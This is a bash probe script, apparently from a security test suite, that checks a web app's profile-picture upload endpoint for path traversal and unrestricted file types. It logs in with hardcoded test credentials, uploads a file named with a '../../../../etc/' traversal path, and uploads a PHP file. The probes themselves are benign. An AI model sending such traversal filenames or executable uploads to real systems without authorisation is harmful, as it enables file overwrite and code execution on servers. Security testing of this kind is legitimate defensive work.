#!/usr/bin/env bash
# Path traversal + unrestricted file type via the direct multipart profile-picture
# upload endpoint (source: "no file type validation", "user-controlled filename",
# "path traversal possible if filename contains ../"). Tests whether Werkzeug's
# secure_filename() sanitization is bypassable and whether arbitrary extensions
# (.php, .phtml) are accepted.
TARGET=${1:-192.0.2.141}
TOKEN=$(curl -s -X POST http://$TARGET:8083/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[FileUploadTraversal] Attempting path-traversal filename..."
echo "probe content" > /tmp/probe_traversal.txt
curl -s --max-time 10 -X POST "http://$TARGET:8083/upload_profile_picture" \
  -H "Authorization: Bearer $TOKEN" \
  -F "profile_picture=@/tmp/probe_traversal.txt;filename=../../../../etc/passwd_probe.txt" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -3

echo "[FileUploadTraversal] Attempting executable extension upload..."
echo "<?php echo 'probe'; ?>" > /tmp/probe.php
curl -s --max-time 10 -X POST "http://$TARGET:8083/upload_profile_picture" \
  -H "Authorization: Bearer $TOKEN" \
  -F "profile_picture=@/tmp/probe.php;filename=probe.php" \
  | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -3

rm -f /tmp/probe_traversal.txt /tmp/probe.php
